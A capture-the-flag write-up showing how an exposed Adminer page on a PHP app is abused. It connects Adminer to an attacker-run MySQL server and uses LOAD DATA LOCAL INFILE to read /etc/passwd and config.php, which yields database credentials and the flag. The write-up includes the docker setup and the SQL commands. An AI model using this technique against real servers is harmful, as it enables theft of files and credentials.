# Challenge 9: A Mysql Story,Dig the Base

![Date](https://img.shields.io/badge/Date-26.12.2026-brightgreen.svg)  
![Value](https://img.shields.io/badge/Value-350-blue.svg) 

## Description 

Our lead from the previous challenge: [E.T. Phone C2](https://github.com/BaadMaro/CTF/tree/main/PwnArena%20Operation%20Wrecking%20Ball/E.T.%20Phone%20C2)
- 162.243.90.43:44344

## Detailed solution 

http://162.243.90.43:44344/

<img width="607" height="411" alt="image" src="https://github.com/user-attachments/assets/d4633fad-8308-4e3d-a5c3-1eb03de5cdb8" />

It's a PHP web app

```
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
```

I did some content discovery which revealed multiple PHP files and full access to `/adminer.php`

```
[Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 114ms]ration: [0:00:01] :: Errors: 0 ::
| URL | http://162.243.90.43:44344/auth.php
    * FUZZ: auth.php

[Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 113ms]ration: [0:00:02] :: Errors: 0 ::
| URL | http://162.243.90.43:44344/config.php
    * FUZZ: config.php

[Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 113ms]ration: [0:00:02] :: Errors: 0 ::
| URL | http://162.243.90.43:44344/logout.php
| --> | index.php
    * FUZZ: logout.php

[Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 112ms]ration: [0:00:02] :: Errors: 0 ::
| URL | http://162.243.90.43:44344/dashboard.php
| --> | index.php
    * FUZZ: dashboard.php

[Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 114ms]uration: [0:00:21] :: Errors: 0 ::
| URL | http://162.243.90.43:44344/files.php
| --> | index.php
    * FUZZ: files.php

[Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 114ms]Duration: [0:00:33] :: Errors: 0 ::
| URL | http://162.243.90.43:44344/operation.php
| --> | index.php
    * FUZZ: operation.php

[Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 114ms]Duration: [0:03:34] :: Errors: 0 ::
| URL | http://162.243.90.43:44344/logout.php?page=dashboard_new.php
| --> | index.php
    * FUZZ: logout.php?page=dashboard_new.php

[Status: 200, Size: 4226, Words: 184, Lines: 52, Duration: 127ms]on: [0:03:35] :: Errors: 0 ::
| URL | http://162.243.90.43:44344/adminer.php
    * FUZZ: adminer.php
```

http://162.243.90.43:44344/adminer.php

<img width="744" height="331" alt="image" src="https://github.com/user-attachments/assets/91a5bdec-5187-49c9-8eb0-b0136939fdfa" />

I tried some default db/user/pass but without success.

We can point our external database here and use a technique that can help us read local files by loading them into our database.

First we create a database and expose it to the internet. I used a MySQL docker container and enabled `LOCAL INFILE` to read files.

```bash
docker run -d \
  --name mysql-server \
  --restart unless-stopped \
  -e MYSQL_ROOT_PASSWORD='Baadmaro123!' \
  -e MYSQL_DATABASE=db \
  -e MYSQL_USER=baadmaro \
  -e MYSQL_PASSWORD='Baadmaro123!' \
  -p 0.0.0.0:33067:3306 \
  mysql:8.4 \
  --local-infile=1
```

After that I used my db details and IP address in adminer to access it. I successfully logged into my db.

Now I used Adminer interface to create a table `CREATE TABLE file (data VARCHAR(256));`

To read local files, we can use this: 

```sql
LOAD DATA LOCAL INFILE '/etc/passwd' 
INTO TABLE db.file
FIELDS TERMINATED BY "\n"
```

After executing the SQL command, I was able to confirm the data

<img width="779" height="500" alt="image" src="https://github.com/user-attachments/assets/9d0ecb2f-30a2-4f67-a52c-dccfab7beb12" />

In content discovery checks, we also found a `/config.php`. In this `/etc/passwd` read, we can see that the user `www-data` and its location is `/var/www`

`config.php` could be located at `/var/www/html`

```sql
LOAD DATA LOCAL INFILE '/var/www/html/config.php'   
INTO TABLE db.file
FIELDS TERMINATED BY "\n"
```

<img width="232" height="173" alt="image" src="https://github.com/user-attachments/assets/39eafd5a-2a52-480a-82c6-ac0894c8edbc" />

I was able to get the app db details. Now I can switch Adminer to this one.

<img width="2559" height="1525" alt="image" src="https://github.com/user-attachments/assets/6b8d7a28-0e14-4f95-92fb-fbd55a8a369e" />

The `relay_config` table:

<img width="1692" height="795" alt="image" src="https://github.com/user-attachments/assets/9e46b096-4ad3-46ab-a733-4b430b80c4a0" />

## Flag 

```
pwn{e3a9002375ea50f365240af51c6048eb}
```

## Lead for next challenge

- Database access via Adminer for the app http://162.243.90.43:44344/
- Local file read via our database via Adminer
